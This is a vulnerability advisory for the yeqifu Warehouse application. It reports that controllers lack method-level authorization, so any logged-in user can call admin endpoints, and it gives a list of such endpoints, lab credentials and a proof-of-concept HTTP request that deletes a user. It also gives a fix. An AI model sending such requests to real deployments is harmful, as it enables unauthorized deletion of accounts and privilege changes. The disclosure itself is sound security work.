# Warehouse — Missing API Authorization (WH-VULN-001)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT / master (2020) |
| Type | Broken Access Control |
| CWE | CWE-862 |
| Auth | Any logged-in user (lab: `lisi` / `123456`) |

## Summary

Shiro loads RBAC `percode` values and the UI hides buttons with `shiro:hasPermission`. Controllers never use `@RequiresPermissions`. Any session can hit admin APIs directly.

## Root cause

Controllers under `com.yeqifu.sys.controller` / `com.yeqifu.bus.controller` have no method-level auth. UI checks in templates are cosmetic.

## Sample endpoints

```
POST /user/deleteUser/{id}
POST /user/saveUserRole?uid=&ids=
POST /role/saveRolePermission?rid=&ids=
GET  /cache/removeAllCache
POST /permission/deletePermission
```

## PoC

Login as `lisi` / `123456`, then:

```http
POST /user/deleteUser/14 HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=SESSION_AFTER_LISI_LOGIN
Accept: application/json, text/plain, */*
Connection: close


```

Expected: `{"code":200,"msg":"删除成功"}`

## Impact

Low-priv account can run admin actions (delete users, assign roles, wipe cache, etc.).

## Fix

Put `@RequiresPermissions` on sensitive endpoints to match `sys_permission.percode`. Method security advisor is already wired — just use it.

## References

- `SECURITY_AUDIT_REPORT.md` §VULN-001
- `POC_VERIFICATION_REPORT.md` §1

## Evidence (auto-captured)

![WH-VULN-001-deleteUser.png](./screenshots/WH-VULN-001-deleteUser.png)
